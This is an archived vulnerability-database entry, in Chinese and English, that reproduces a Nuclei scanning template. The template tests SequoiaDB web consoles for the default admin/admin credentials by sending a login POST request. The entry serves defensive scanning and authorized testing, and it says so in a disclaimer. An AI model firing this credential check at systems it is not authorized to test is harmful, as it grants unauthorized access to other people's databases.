---
title: 'sequoiadb-default-login: SequoiaDB Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: SequoiaDB
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sequoiadb/sequoiadb-default-login.yaml
biupoc_url: https://poc.biu.life/ti/PSX4yoGgbddSuXsZiosUdeP3fsd-uujTctBI2kaoqo-YKzsPIQohYT5KGeHhrnFou9aUS_JnNcFxbwtCwQ
references:
- https://github.com/ping-0day/templates/blob/main/sequoiadb-workflow.yaml
- https://github.com/ping-0day/templates
- https://github.com/projectdiscovery/nuclei-templates
- https://www.sequoiadb.com/
- https://doc.sequoiadb.com/cn/sequoiadb_back-cat_id-1483944517-edition_id-208
---

# sequoiadb-default-login: SequoiaDB Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PSX4yoGgbddSuXsZiosUdeP3fsd-uujTctBI2kaoqo-YKzsPIQohYT5KGeHhrnFou9aUS_JnNcFxbwtCwQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SequoiaDB
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SequoiaDB default admin credentials were discovered.

## PoC

```yaml
id: sequoiadb-default-login

info:
  name: SequoiaDB Default Login
  author: dhiyaneshDk
  severity: high
  description: SequoiaDB default admin credentials were discovered.
  reference:
    - https://www.sequoiadb.com/en/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: default-login,sequoiadb,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Accept: */*
        X-Requested-With: XMLHttpRequest
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.69 Safari/537.36
        SdbLanguage: en

        cmd=login&user={{username}}&passwd={{md5(password)}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: dsl
        dsl:
          - contains(tolower(header), 'sdbsessionid')

      - type: word
        part: body
        words:
          - '{ "errno": 0 }'
# digest: 490a00463044022056f09061e6db34d33811906d301f18db834fd4f1bc5da5c0937a99dac5ac0061022037462b421f4f7141e4cda3fdfaeb959d8e025a9f5c2b53adabf18a6de9fb7878:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sequoiadb-default-login-sequoiadb-default-login.yaml`](../../pocs/2025/2025_sequoiadb-default-login-sequoiadb-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sequoiadb/sequoiadb-default-login.yaml
- https://github.com/ping-0day/templates/blob/main/sequoiadb-workflow.yaml
- https://github.com/ping-0day/templates
- https://github.com/projectdiscovery/nuclei-templates
- https://www.sequoiadb.com/
- https://doc.sequoiadb.com/cn/sequoiadb_back-cat_id-1483944517-edition_id-208
